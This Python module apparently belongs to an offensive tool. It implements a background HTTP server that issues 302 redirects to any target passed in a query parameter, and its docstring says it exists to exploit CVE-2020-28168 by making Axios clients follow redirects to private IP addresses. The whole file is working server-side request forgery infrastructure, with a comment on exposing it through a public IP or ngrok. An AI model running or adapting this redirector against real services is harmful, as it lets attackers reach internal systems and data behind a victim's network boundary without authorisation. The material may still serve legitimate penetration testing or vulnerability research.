from __future__ import annotations

import asyncio
import contextlib
import socket

import uvicorn
from starlette.applications import Starlette
from starlette.responses import PlainTextResponse, RedirectResponse
from starlette.routing import Route

from .exceptions import RedirectServerError


class RedirectServer:
    """
    Built-in HTTP server that responds with 302 redirects to arbitrary internal targets.
    Used to exploit CVE-2020-28168 where Axios follows redirects to private IPs.
    """
    def __init__(self, host: str = "0.0.0.0", port: int = 0, public_base: str | None = None):
        self.host = host
        self.port = port
        self.public_base = public_base  # e.g., http://public-ip:8080 or ngrok URL
        self._server: uvicorn.Server | None = None
        self._server_task: asyncio.Task | None = None
        self._actual_port: int | None = None
        self.app = self._create_app()

    def _create_app(self) -> Starlette:
        async def redirect_endpoint(request):
            to = request.query_params.get("to")
            if not to:
                return PlainTextResponse("Missing 'to' parameter", status_code=400)
            return RedirectResponse(url=to, status_code=302)

        async def health(request):
            return PlainTextResponse("OK")

        routes = [
            Route("/redirect", redirect_endpoint, methods=["GET"]),
            Route("/health", health, methods=["GET"]),
        ]
        return Starlette(routes=routes)

    def _bind_host(self) -> str:
        if self.host in {"0.0.0.0", "::"}:
            return ""
        return self.host

    def _reserve_or_check_port(self) -> int:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.bind((self._bind_host(), self.port))
                return sock.getsockname()[1]
        except OSError as exc:
            raise RedirectServerError(
                f"Redirect server port {self.port} is not available"
            ) from exc

    async def start(self) -> str:
        """Starts the server in the background and returns the public base URL."""
        if self._server_task is not None and not self._server_task.done():
            raise RedirectServerError("Redirect server is already running")

        self.port = self._reserve_or_check_port()
        config = uvicorn.Config(
            self.app,
            host=self.host,
            port=self.port,
            log_level="warning",
            loop="asyncio",
        )
        self._server = uvicorn.Server(config)
        self._server_task = asyncio.create_task(self._server.serve())

        deadline = asyncio.get_running_loop().time() + 5
        while not self._server.started:
            if self._server_task.done():
                try:
                    await self._server_task
                except BaseException as exc:
                    raise RedirectServerError("Redirect server failed to start") from exc
                raise RedirectServerError("Redirect server stopped before startup completed")
            if asyncio.get_running_loop().time() >= deadline:
                await self.stop()
                raise RedirectServerError("Timed out while starting redirect server")
            await asyncio.sleep(0.05)

        self._actual_port = self.port
        base = self.public_base or f"http://127.0.0.1:{self._actual_port}"
        return base

    async def stop(self):
        if self._server is not None:
            self._server.should_exit = True

        if self._server_task is not None and not self._server_task.done():
            try:
                await asyncio.wait_for(self._server_task, timeout=5)
            except TimeoutError:
                self._server_task.cancel()
                with contextlib.suppress(asyncio.CancelledError):
                    await self._server_task

        self._server_task = None
        self._server = None
